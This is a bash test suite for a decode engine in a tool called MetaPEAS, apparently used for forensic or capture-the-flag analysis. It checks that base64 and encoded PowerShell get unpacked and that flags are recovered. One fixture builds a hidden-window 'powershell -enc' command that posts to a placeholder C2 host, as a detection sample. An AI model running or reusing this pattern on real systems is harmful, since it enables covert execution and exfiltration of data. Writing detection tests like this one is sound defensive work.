#!/usr/bin/env bash
# MetaPEAS — Recursive decode engine tests (Python core + juicy wiring).
set -e
source "$(dirname "$0")/../helpers.sh"

test_suite_start "Recursive Decode Engine Tests"

TMP=$(mktemp -d)
trap 'rm -rf "$TMP"' EXIT

skip_if_no_tool python3 "recursive decode engine tests" || {
  test_suite_end
  exit 0
}

# ─── Fixture 1: PowerShell -enc payload (UTF-16LE -> base64) ────────────────
python3 - "$TMP/ps_enc.txt" <<'PY'
import base64
import sys

script = "$config='QUJD'; Invoke-WebRequest -Uri $c2 -Method Post"
token = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
with open(sys.argv[1], "w", encoding="ascii") as handle:
    handle.write("powershell.exe -nop -w hidden -enc " + token + "\n")
PY

out=$(cd "$ROOT_DIR" && "$ROOT_DIR/metapeas" --no-color \
  --config "$ROOT_DIR/metapeas.conf" "$TMP/ps_enc.txt" 2>&1)
assert_contains "$out" "Encoded PowerShell payload decoded" \
  "PowerShell -enc payload decoded to an execution finding"
assert_contains "$out" "Invoke-WebRequest" \
  "decoded PowerShell marker surfaced in output"

# ─── Fixture 2: nested base64 flag (depth 2) ────────────────────────────────
python3 - "$TMP/nested.txt" <<'PY'
import base64
import sys

inner = base64.b64encode(b"RAIJIN{nested_decode_ok}").decode("ascii")
outer = base64.b64encode(inner.encode("ascii")).decode("ascii")
with open(sys.argv[1], "w", encoding="ascii") as handle:
    handle.write(outer + "\n")
PY

out=$(cd "$ROOT_DIR" && "$ROOT_DIR/metapeas" --no-color \
  --config "$ROOT_DIR/metapeas.conf" "$TMP/nested.txt" 2>&1)
assert_contains "$out" "nested_decode_ok" \
  "nested base64 flag recovered from the artifact"
assert_contains "$out" "Decoded flag (recursive decode engine)" \
  "nested flag reported by the recursive decode engine"

# ─── Fixture 3: base64 token longer than 300 chars ──────────────────────────
python3 - "$TMP/long.txt" <<'PY'
import base64
import sys

plain = "A" * 1200 + "KIDLAT{long_token_ok}"
token = base64.b64encode(plain.encode("ascii")).decode("ascii")
assert len(token) > 300
with open(sys.argv[1], "w", encoding="ascii") as handle:
    handle.write(token + "\n")
PY

out=$(cd "$ROOT_DIR" && "$ROOT_DIR/metapeas" --no-color \
  --config "$ROOT_DIR/metapeas.conf" "$TMP/long.txt" 2>&1)
assert_contains "$out" "KIDLAT{long_token_ok}" \
  "base64 token >300 chars decoded to a flag"
assert_contains "$out" "Decoded flag (recursive decode engine)" \
  "long-token flag reported by the recursive decode engine"

# ─── Fixture 4: direct module JSONL contract on the nested fixture ──────────
module_out=$(python3 "$ROOT_DIR/metapeas_core/decode.py" "$TMP/nested.txt")
rc=$?
assert_exit_code 0 $rc "decode.py exits 0 on a readable file"

printf '%s\n' "$module_out" > "$TMP/decode.jsonl"
check=$(python3 - "$TMP/decode.jsonl" <<'PY' 2>/dev/null || echo bad
import json
import sys

ok = False
summary = False
with open(sys.argv[1], encoding="utf-8") as handle:
    for line in handle:
        line = line.strip()
        if not line:
            continue
        record = json.loads(line)
        if record.get("summary"):
            summary = True
        if (
            record.get("kind") == "flag"
            and "nested_decode_ok" in record.get("value", "")
            and record.get("depth") == 2
        ):
            ok = True
print("ok" if ok and summary else "bad")
PY
)
assert_contains "$check" "ok" \
  "decode.py emits valid JSONL with a depth-2 flag and summary"

test_suite_end
